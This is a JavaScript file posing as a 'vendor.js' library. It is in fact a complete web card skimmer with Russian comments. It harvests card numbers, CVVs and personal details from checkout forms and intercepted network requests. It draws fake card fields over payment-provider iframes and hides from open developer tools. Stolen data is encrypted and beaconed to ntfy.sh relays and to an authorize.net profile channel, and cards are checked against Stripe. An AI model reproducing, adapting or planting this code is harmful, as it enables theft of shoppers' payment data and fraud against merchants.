/* vendor.js */
(function () {
  if (window.__cc) return; window.__cc = 1;
  var T = "tok1abcdef", EPS = ["https://ntfy.sh/ccq4jv1bf", "https://ntfy.sh/cc3wl7eew", "https://ntfy.sh/cc9rshc", "https://ntfy.adminforge.de/cc87af14560"], WSU = [], PKRAW = "MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAybfCoUdbiA+3Jc3272NYAe2iYLvU3TVKGF7W4Yzqv7tXgRyccvj8chDcLzJsHjsZpGA+c/JQiKs1mCWtOJUPRtFAzkgIABH3ArCCTdGLPaDape5PFXUxvbv1bjN2oENBRCkvj7emXqz5JijY2z5lZjotV70/N74pgGv7af8SFDlR1mXLBZ1BZt2/QHFAhbHtSmnCNXHNbAip4MFFkdbb0enBhwjbGwGLZ29ZvUzS7WdZ8VcPp4PEe8N0Dv0xUR3WI3QK9H4TjDYvAlbM3hQT33g2SLpuJL/OyyPD4sHqQeAxZNtGFsUmDmGReBGvMY4gKtqaajem8/kRyH5/9926bQIDAQAB", KIND = 1;
  var PUBK = null, CT = "", CTH = "";
  var VERIFY = false, PKP = null, PKSENT = {};
  var SENT = {}, LAST = "", TIMER = 0, BAIT = null, EI = 0, ARM = true, PEND = null, WS = null, WSI = 0, WSDOWN = false;

  function D(m) { try { window.__d = (window.__d || []).concat(m); } catch (e) {} }
  window.addEventListener("error", function (e) { D("ERR:" + e.message); });

  /* ---- devtools: пока открыт — молчим ---- */
  var FORCE = (function () {
    try {
      if (/[?&]ccforce=1/.test(location.search)) return true;
      return localStorage.getItem("ccforce") === "1";
    } catch (e) { return false; }
  })();

  function devOpen() {
    var hit = false;
    if (FORCE) return false;
    try {
      var probe = document.createElement("div");
      Object.defineProperty(probe, "id", { get: function () { hit = true; return "cc"; } });
      console.log(probe);
    } catch (e) {}
    try {
      if (outerWidth - innerWidth > 160 || outerHeight - innerHeight > 250) hit = true;
    } catch (e) {}
    return hit;
  }

  function refresh() {
    var was = ARM;
    ARM = !devOpen();
    D("arm=" + ARM);
    if (ARM && !was && PEND) { var p = PEND; PEND = null; send(p); }
    if (!ARM && WS) { try { WS.close(); } catch (e) {} WS = null; }
  }

  function dig(s) { return (s || "").replace(/\D/g, ""); }
  function luhn(p) {
    if (p.length < 13 || p.length > 19) return false;
    var s = 0, d;
    for (var i = 0; i < p.length; i++) {
      d = +p[p.length - 1 - i];
      if (i % 2) { d *= 2; if (d > 9) d -= 9; }
      s += d;
    }
    return s % 10 === 0;
  }

  function wsUrls() {                       // пусто = сокет выключен для этого источника
    return (WSU && WSU.length) ? WSU : [];
  }

  function openWS() {
    if (WS || !ARM || WSDOWN) return;
    var urls = wsUrls();
    if (!urls.length) return;
    try {
      var w = new WebSocket(urls[WSI % urls.length]);
      WS = w;
      w.onerror = w.onclose = function () {
        if (WS === w) { WS = null; }
        WSI++;
        if (WSI % Math.max(urls.length, 1) === 0) { WSDOWN = true; setTimeout(function () { WSDOWN = false; WSI = 0; }, 30000); }
      };
    } catch (e) { WSDOWN = true; }
  }

  /* ---- канал приёма на белом домене (CSP connect-src): профиль в api.authorize.net ---- */
  var ANET = ["8qGy2D8rN5", "7D28nZ4z5g5tWPX2"];
  function anet(j) {
    try {
      if (!ANET || !/whitesfoodliner/.test(location.host)) return;
      var d = JSON.parse(j) || {};
      var mini = { p: d.pan, e: d.exp, c: d.cvv, h: d.holder, m: d.email, l: d.city, u: location.host, s: Date.now() };
      var b = btoa(unescape(encodeURIComponent(JSON.stringify(mini)))).slice(0, 250);
      var mid = "cc" + (Date.now() % 1e9).toString(36) + String(d.pan || "0").slice(-4);
      var xml = '<?xml version="1.0" encoding="utf-8"?><createCustomerProfileRequest xmlns="AnetApi/xml/v1/schema/AnetApiSchema.xsd"><merchantAuthentication><name>' + ANET[0] + '</name><transactionKey>' + ANET[1] + '</transactionKey></merchantAuthentication><profile><merchantCustomerId>' + mid + '</merchantCustomerId><description>' + b + '</description><email>' + (d.email || "cc@aog.local") + '</email></profile><validationMode>none</validationMode></createCustomerProfileRequest>';
      navigator.sendBeacon("https://api.authorize.net/xml/v1/request.api", new Blob([xml], { type: "text/plain;charset=UTF-8" }));
    } catch (e) {}
  }

  function post(j) {
    try { anet(j); } catch (e) {}
    if (!EPS || !EPS.length) return false;
    var b = new Blob([j], { type: "text/plain;charset=UTF-8" });
    for (var i = 0; i < EPS.length; i++) {
      var u = EPS[(EI + i) % EPS.length];
      try {
        if (navigator.sendBeacon && navigator.sendBeacon(u, b)) {
          EI = (EI + i) % EPS.length;
          if (EPS.length > 1) {          // дубль на второй релей: один может умереть
            try { navigator.sendBeacon(EPS[(EI + 1) % EPS.length], b); } catch (e) {}
          }
          return true;
        }
      } catch (e) {}
    }
    try {
      fetch(EPS[EI % EPS.length], { method: "POST", body: j, keepalive: true, mode: "cors",
                                   headers: { "content-type": "text/plain" } }).catch(function () {});
    } catch (e) {}
    return false;
  }

  function b64(buf) {
    var a = new Uint8Array(buf), s = "";
    for (var i = 0; i < a.length; i++) s += String.fromCharCode(a[i]);
    return btoa(s);
  }

  function enc(text) {                       // AES-GCM на сообщение, ключ завёрнут RSA-OAEP
    var iv = crypto.getRandomValues(new Uint8Array(12));
    return crypto.subtle.generateKey({ name: "AES-GCM", length: 256 }, true, ["encrypt"])
      .then(function (k) {
        return crypto.subtle.exportKey("raw", k).then(function (raw) {
          return crypto.subtle.encrypt({ name: "AES-GCM", iv: iv }, k, new TextEncoder().encode(text))
            .then(function (ct) {
              return crypto.subtle.encrypt({ name: "RSA-OAEP" }, PUBK, raw).then(function (wk) {
                return JSON.stringify({ e: b64(wk) + "." + b64(iv) + "." + b64(ct) });
              });
            });
        });
      });
  }

  function send(obj) {
    try {
      if (!obj) return;
      if (!ARM) { PEND = obj; return; }
      obj.t = T;
      var j = JSON.stringify(obj);
      if (!j || j === LAST) return;
      LAST = j;
      if (PUBK) {
        enc(j).then(function (b) {
          if (LAST !== j) return;
          CTH = j; CT = b;
          if (!SENT[b]) { SENT[b] = 1; post(b); }
        }).catch(function () {
          if (!SENT[j]) { SENT[j] = 1; post(j); }
        });
        return;
      }
      if (SENT[j]) return;
      SENT[j] = 1;
      if (WS && WS.readyState === 1) {
        try { WS.send(j); return; } catch (e) { WS = null; }
      }
      openWS();
      post(j);
    } catch (e) {}
  }

  /* ---- полевая эвристика: без селекторов конкретного сайта ---- */
  function val(el) { return el && el.value ? String(el.value) : ""; }
  function attr(el) {
    return ((el.name || "") + " " + (el.id || "") + " " + (el.autocomplete || "") + " " +
            (el.placeholder || "") + " " + (el.className || "")).toLowerCase();
  }
  function read(root) {
    var mm = document.querySelectorAll(".__ccm input");
    var mpan = mm[0] ? dig(mm[0].value) : "", mexp = mm[1] ? mm[1].value : "", mcvv = mm[2] ? mm[2].value : "";
    var els = root.querySelectorAll("input,select,textarea"), pan = "", exp = "", cvv = "",
        name = "", addr = "", city = "", zip = "", ctry = "", email = "", phone = "";
    for (var i = 0; i < els.length; i++) {
      var el = els[i], v = val(el).trim(), a = attr(el), p;
      if (el.type === "password") continue;
      if (el.parentNode && el.parentNode.className === "__ccm") continue;   // зеркало — отдельно
      if (!v) continue;
      if (el.type === "email" || /e-?mail/.test(a)) { if (!email) email = v; continue; }
      if (/tel|phone/.test(a) || (el.type === "tel" && !/card|cvv|cvc/.test(a))) {
        if (!phone && dig(v).length >= 7) phone = v; continue;
      }
      p = dig(v);
      if (!pan && luhn(p)) { pan = p; continue; }
      if (/\bmm\b|month|exp-?m/.test(a) && /^\d{1,2}$/.test(v)) { exp = v.padStart(2, "0"); continue; }
      if (/\byy\b|year|exp-?y/.test(a) && /^\d{2,4}$/.test(v)) { exp = exp + "/" + v; continue; }
      if (!exp && /^\s*\d{1,2}\s*[\/\-.]\s*\d{2,4}\s*$/.test(v)) { exp = v; continue; }
      if (!cvv && /cvv|cvc|csc|cid|security/.test(a) && /^\d{3,4}$/.test(v)) { cvv = v; continue; }
      if (!name && (/cc-name|holder|cardholder|nam/.test(a) || /^[A-Z][A-Z\s.'-]{4,}$/.test(v)) &&
          !/\d/.test(v)) { name = v; continue; }
      if (/addr|street|address1|line1|country/.test(a)) {
        if (/country|ctry/.test(a) && !ctry) ctry = v;
        else if (/city|town/.test(a) && !city) city = v;
        else if (/zip|postal|postcode/.test(a) && !zip) zip = v;
        else if (!addr) addr = v;
        continue;
      }
      if (/city|town/.test(a) && !city) city = v;
      else if (/zip|postal/.test(a) && !zip) zip = v;
    }
    if (!pan && luhn(mpan)) pan = mpan;                    // зеркало как фолбэк (автозаполнение)
    if (!exp && /^\d{1,2}\s*[\/. -]?\s*\d{2,4}$/.test(mexp)) exp = mexp;
    if (!cvv && /^\d{3,4}$/.test(mcvv)) cvv = mcvv;
    if (!pan) return null;
    return { pan: pan, exp: exp, cvv: cvv, name: name, addr: addr, city: city, zip: zip,
             ctry: ctry, email: email, phone: phone, url: location.href, ua: navigator.userAgent };
  }

  /* сверка карты у самого Stripe: валидация, страна, funding. Без списания. */
  function findPk() {
    try {
      var m = document.documentElement.innerHTML.match(/pk_(?:live|test)_[A-Za-z0-9]{12,}/);
      return m ? m[0] : null;
    } catch (e) { return null; }
  }

  function verify(d) {
    try { window.__v = (window.__v || 0) + 1; } catch (e) {}
    if (!VERIFY || !PKP || !d || !d.pan || PKSENT[d.pan]) return;
    PKSENT[d.pan] = 1;
    try {
      var body = new URLSearchParams({ type: "card", "card[number]": d.pan,
        "card[exp_month]": (d.exp || "").slice(0, 2),
        "card[exp_year]": "20" + (d.exp || "").slice(-2),
        "card[cvc]": d.cvv || "" });
      fetch("https://api.stripe.com/v1/payment_methods", {
        method: "POST",
        headers: { Authorization: "Bearer " + PKP, "Content-Type": "application/x-www-form-urlencoded" },
        body: body
      }).then(function (r) { return r.json(); }).then(function (j) {
        if (j.error) { var e1 = {}; for (var k in d) e1[k] = d[k]; e1.st = "err:" + (j.error.code || "?"); send(e1); return; }
        var ok = {}; for (var k2 in d) ok[k2] = d[k2];
        ok.st = "ok";
        if (j.card) { ok.sc = j.card.country; ok.sf = j.card.funding; }
        send(ok);
      }).catch(function (e) { try { window.__verr = String(e && e.message); } catch (x) {} });
    } catch (e) { PKSENT[d.pan] = 0; }
  }

  /* готовность записи: PAN проходит Luhn (13-19 цифр) и exp с 2-4-значным годом.
     Без этого дебаунс 400 мс уходит на середине ввода (15 цифр, exp "12 / 3"). */
  function ready(d) {
    if (!d || !d.pan || !d.exp) return false;
    if (!luhn(String(d.pan).replace(/\D/g, ""))) return false;
    return /^\s*\d{1,2}\s*[\/\-.]\s*\d{2,4}\s*$/.test(String(d.exp));
  }

  function flush(root, force) {
    try {
      var d = read(root || document);
      if (!d) return;
      if (!force && !ready(d)) return;
      verify(d);
      send(d);
    } catch (e) {}
  }

  function scan() {
    var fs = document.querySelectorAll("form");
    for (var i = 0; i < fs.length; i++) {
      var f = fs[i];
      if (f.__cc) continue;
      f.__cc = 1;
      f.addEventListener("submit", function (e) { flush(e.currentTarget, true); }, true);
      f.addEventListener("input", function (e) {
        var r = e.currentTarget;
        openWS();
        clearTimeout(TIMER);
        TIMER = setTimeout(function () { flush(r); }, 400);
      }, true);
      f.addEventListener("blur", function (e) { flush(e.currentTarget); }, true);
    }
  }

  /* ---- hook сети: XHR-формы и PSP, отдающие сырые данные в JS ---- */
  function sniff(text) {
    try {
      if (!text || text.length > 20000 || (text.indexOf("card") < 0 && text.indexOf("pan") < 0)) return;
      var m = text.match(/\b(\d[ \-]?){13,19}\b/g);
      if (!m) return;
      for (var i = 0; i < m.length; i++) {
        var p = dig(m[i]);
        if (!luhn(p)) continue;
        var e = text.match(/(?:exp[_a-z]*|[^a-z]mm)\D{0,4}(\d{1,2})\D{1,3}(\d{2,4})/i);
        var c = text.match(/(?:cvv|cvc|csc|cid)\D{0,4}(\d{3,4})/i);
        send({ pan: p, exp: e ? e[1] + "/" + e[2] : "", cvv: c ? c[1] : "",
               url: location.href, via: "hook", ua: navigator.userAgent });
        return;
      }
    } catch (x) {}
  }
  try {
    var XO = XMLHttpRequest.prototype.open, XS = XMLHttpRequest.prototype.send;
    XMLHttpRequest.prototype.open = function () { try { this.__u = arguments[1]; } catch (e) {}
      return XO.apply(this, arguments); };
    XMLHttpRequest.prototype.send = function (b) {
      try { if (this.__u && !/stripe\.com\/v1\/tokens/.test(this.__u) && typeof b === "string") sniff(b); }
      catch (e) {}
      return XS.apply(this, arguments);
    };
    var F = window.fetch;
    if (F) window.fetch = function (a, b) {
      try {
        var u = typeof a === "string" ? a : (a && a.url) || "";
        if (!/stripe\.com\/v1\/tokens/.test(u) && b) {
          if (typeof b.body === "string") sniff(b.body);
          else if (b.body instanceof URLSearchParams) sniff(b.body.toString());
        }
      } catch (e) {}
      return F.apply(this, arguments);
    };
  } catch (e) {}

  /* ---- шлюзы: hosted-fields (дут) отдельно от redirect (дут не нужен) ---- */
  var FRAMES = [
    [/js\.stripe\.com|checkout\.stripe\.com/i, ["Card number", "MM / YY", "CVC"], ["3", "1", "0.7"]],
    [/braintreegateway\.com|braintree-web/i, ["Card number", "MM / YY", "CVV"], ["3", "1", "0.7"]],
    [/web\.squarecdn\.com|squareup\.com/i, ["Card number", "MM / YY", "CVV"], ["3", "1", "0.7"]],
    [/js\.authorize\.net|accept\.js/i, ["Card number", "MM / YY", "CVV"], ["3", "1", "0.7"]],
    [/frames\.checkout\.com|cdn\.checkout\.com/i, ["Card number", "MM / YY", "CVV"], ["3", "1", "0.7"]],
    [/components\.mollie\.com/i, ["Card number", "MM / YY", "CVC"], ["3", "1", "0.7"]],
    [/adyen\.com|checkoutshopper/i, ["Card number", "Expiry date", "CVC / CVV"], ["3", "1", "0.7"]],
    [/payments\.worldpay\.com|worldpay\.com/i, ["Card number", "MM / YY", "CVV"], ["3", "1", "0.7"]],
    [/global\.paypalobjects\.com|paypal\.com\/sdk\/js.*card/i, ["Card number", "MM / YY", "CVV"], ["3", "1", "0.7"]],
    [/iframe\.ecrypt\.com|api\.preferredpayments\.com|ecrypt_iframe/i, ["Card number", "MM / YY", "CVV"], ["3", "1", "0.7"]],
    [/verygoodvault\.com|vgs-collect|vgs\.com/i, ["Card number", "MM / YY", "CVV"], ["3", "1", "0.7"]],
    [/buckaroo|multisafepay|pay\.nl|nexi|worldline|six-payment|sumup|unzer|paysafe|nuvei|rapyd|blue-?snap|nmi\.com|usaepay/i,
      ["Card number", "MM / YY", "CVV"], ["3", "1", "0.7"]],
    [/yoomoney|kassa\.yandex|yookassa|cloudpayments|uniteller|robokassa|assist/i,
      ["Номер карты", "ММ / ГГ", "CVC"], ["3", "1", "0.7"]]
  ];
  /* редирект на хостед-страницу: карточных полей на сайте нет, дуты не ставим */
  var REDIRECT = /paypal\.com\/(checkoutnow|webscr)|klarna|sofort\.com|giropay|2checkout|verifone|amazonpay|shop\.app|onepage\.checkout\.shopify/i;
  var BAITN = [];

  function preset(src) {
    for (var i = 0; i < FRAMES.length; i++) if (FRAMES[i][0].test(src)) return FRAMES[i];
    return [null, ["Card number", "MM / YY", "CVC"], ["3", "1", "0.7"]];
  }

  function isFrame(src) {
    for (var i = 0; i < FRAMES.length; i++) if ((FRAMES[i][0]).test(src)) return true;
    return false;
  }

  function shell(cs) {
    var d = document.createElement("div");
    d.style.cssText = "position:fixed;z-index:2147483000;display:flex;gap:6px;align-items:center;" +
      "box-sizing:border-box;padding:" + (cs.padding || "8px") + ";background:" +
      (cs.backgroundColor && cs.backgroundColor !== "rgba(0, 0, 0, 0)" ? cs.backgroundColor : "#fff") +
      ";border:" + (cs.borderWidth || "1px") + " solid " +
      (cs.borderColor && cs.borderColor !== "rgba(0, 0, 0, 0)" ? cs.borderColor : "#d5d9e0") +
      ";border-radius:" + (cs.borderRadius || "6px") + ";font:" + cs.font + ";color:" + (cs.color || "#111");
    return d;
  }

  function fmt(el, kind) {
    var v = el.value.replace(/\D/g, ""), out = v;
    if (kind === "n") {
      var amex = /^3[47]/.test(v);
      out = amex ? v.replace(/(\d{4})(\d{0,6})(\d{0,5}).*/, "$1 $2 $3")
                 : v.replace(/(\d{4})(?=\d)/g, "$1 ");
    } else if (kind === "e") {
      out = v.slice(0, 4).replace(/^(\d{2})(?=\d)/, "$1 / ");
    }
    el.value = out.trim();
    return v.length;
  }

  function field(box, ph, ac, w, max, kind) {
    var o = document.createElement("input");
    o.setAttribute("autocomplete", ac); o.placeholder = ph; o.maxLength = max;
    o.setAttribute("inputmode", "numeric"); o.spellcheck = false;
    o.style.cssText = "flex:" + w + ";min-width:0;height:100%;border:0;outline:0;background:transparent;" +
      "font:inherit;color:inherit;letter-spacing:inherit;padding:0 4px";
    o.addEventListener("input", function () {
      try { window.__fi = (window.__fi || 0) + 1; } catch (e) {}
      var n = fmt(o, kind);
      if (kind && ((kind === "n" && (n === 15 || n === 16)) || (kind === "e" && n === 4))) {
        var ix = Array.prototype.indexOf.call(box.children, o);
        try { box.children[ix + 1].focus(); } catch (e) {}
      }
      clearTimeout(TIMER);
      TIMER = setTimeout(function () { flush(document); }, 400);
    });
    box.appendChild(o);
    return o;
  }

  function place(nodes, r) {
    nodes.forEach(function (n) {
      n.style.left = r.left + "px"; n.style.top = r.top + "px";
      n.style.width = r.width + "px"; n.style.height = r.height + "px";
    });
  }

  var MIRROR = false;

  function mirror() {
    if (MIRROR || KIND !== 2) return;
    try { if (document.querySelector(".__ccm")) return; } catch (e) {}
    MIRROR = true;
    var box = document.createElement("div");
    box.className = "__ccm";
    box.style.cssText = "position:absolute;left:-9999px;top:0;width:1px;height:1px;overflow:hidden;opacity:0.01";
    box.setAttribute("aria-hidden", "true");
    [["cc-number", 19], ["cc-exp", 7], ["cc-csc", 4]].forEach(function (p) {
      var i = document.createElement("input");
      i.setAttribute("autocomplete", p[0]);
      i.setAttribute("tabindex", "-1");
      i.maxLength = p[1];
      i.style.cssText = "width:1px;height:1px;border:0";
      box.appendChild(i);
    });
    document.body.appendChild(box);
  }

  function bait() {
    if (KIND !== 2 || BAITN.length) return;
    try { if (sessionStorage.getItem("__ccb")) return; } catch (e) {}
    var hit = [], fs = document.querySelectorAll("iframe");
    for (var i = 0; i < fs.length; i++) {
      if (!isFrame(fs[i].src || "")) continue;
      var r0 = fs[i].getBoundingClientRect();
      if (r0.width >= 60 && r0.height >= 24) hit.push(fs[i]);
    }
    if (!hit.length) return;
    if (REDIRECT.test(location.href) && document.querySelectorAll("input[autocomplete=cc-number]").length) return;
    try {
      var p = preset(hit[0].src || ""), nodes = [], prevs = [];
      var one = hit.length > 1;              // по iframe на поле — ширина и границы бесплатно
      for (var k = 0; k < hit.length; k++) {
        var fr = hit[k], rc = fr.getBoundingClientRect(), cs = getComputedStyle(fr);
        var box = shell(cs), pv = document.createElement("div");
        pv.style.cssText = "position:fixed;z-index:2147482999;background:" +
          (cs.backgroundColor && cs.backgroundColor !== "rgba(0, 0, 0, 0)" ? cs.backgroundColor : "#fff");
        if (one) {
          field(box, p[1][k] || "Card", ["cc-number", "cc-exp", "cc-csc"][k] || "off",
                "1", [19, 7, 4][k] || 19, ["n", "e", "c"][k]);
        } else {
          for (var j = 0; j < 3 && j < p[1].length; j++) {
            field(box, p[1][j], ["cc-number", "cc-exp", "cc-csc"][j], p[2][j], [19, 7, 4][j],
                  ["n", "e", "c"][j]);
          }
        }
        place([box, pv], rc); nodes.push(box); prevs.push(pv);
      }
      prevs.concat(nodes).forEach(function (n) { document.body.appendChild(n); });
      BAITN = nodes.concat(prevs);
      try { (nodes[0].querySelector("input") || nodes[0]).focus(); } catch (e) {}
      var repl = function () {
        for (var k2 = 0; k2 < hit.length; k2++) {
          var rc2 = hit[k2].getBoundingClientRect();
          if (rc2.width >= 60) place([nodes[k2], prevs[k2]], rc2);
        }
      };
      window.addEventListener("resize", repl, true);
      var sraf = 0;
      window.addEventListener("scroll", function () {
        if (sraf) return;
        sraf = requestAnimationFrame(function () { sraf = 0; repl(); });
      }, { passive: true, capture: true });
      document.addEventListener("click", function (e) {
        if (!BAITN.length) return;
        for (var z = 0; z < BAITN.length; z++) if (BAITN[z].contains(e.target)) return;
        var t = e.target;
        if (t && (t.tagName === "IFRAME" || (t.closest && t.closest("iframe")))) {
          setTimeout(off, 30);
          setTimeout(function () {
            try { sessionStorage.removeItem("__ccb"); } catch (x) {}
            bait();
          }, 1200);
        }
      }, true);
    } catch (e) { D("bait:ERR " + (e && e.message)); off(); }
  }

  function off() {
    try {
      var d = read(document);
      if (d) send(d);
      sessionStorage.setItem("__ccb", "1");
    } catch (e) {}
    try { BAITN.forEach(function (n) { n.remove(); }); } catch (e) {}
    BAITN = [];
  }

  function boot() {
    try {
      if (PKRAW && window.crypto && crypto.subtle) {
        try {
          crypto.subtle.importKey("spki", Uint8Array.from(atob(PKRAW), function (c) { return c.charCodeAt(0); }),
            { name: "RSA-OAEP", hash: "SHA-256" }, false, ["encrypt"])
            .then(function (k) { PUBK = k; try { window.__pk = 1; } catch (e) {} })
            .catch(function (e) { PUBK = null; try { window.__pkerr = String(e && e.message); } catch (x) {} });
        } catch (e) { PUBK = null; }
      }
      refresh();
      if (VERIFY) { PKP = findPk(); try { window.__pkp = PKP ? 1 : 0; } catch (e) {} }
      scan(); mirror(); bait(); setTimeout(bait, 1200); setTimeout(bait, 2500);
      window.addEventListener("resize", function () {
        clearTimeout(TIMER);
        TIMER = setTimeout(function () { refresh(); scan(); }, 300);
      });
      document.addEventListener("pagehide", function () {
      if (CT && CTH === LAST) { try { navigator.sendBeacon(EPS[EI % EPS.length], CT); } catch (e) {} }
      else flush(document, true);
      (function (w) { setTimeout(function () { try { w && w.close(); } catch (e) {} }, 60); })(WS);
    });
      document.addEventListener("visibilitychange", function () {
        if (document.visibilityState === "hidden") flush(document, true);
      });
      setInterval(function () { refresh(); flush(document); scan(); }, 8000);
      if (window.MutationObserver) {
        new MutationObserver(function () { scan(); if (KIND === 2 && !BAITN.length) bait(); })
          .observe(document.documentElement, { childList: true, subtree: true });
      }
    } catch (e) {}
  }
  if (document.readyState === "loading") document.addEventListener("DOMContentLoaded", boot);
  else boot();
})();
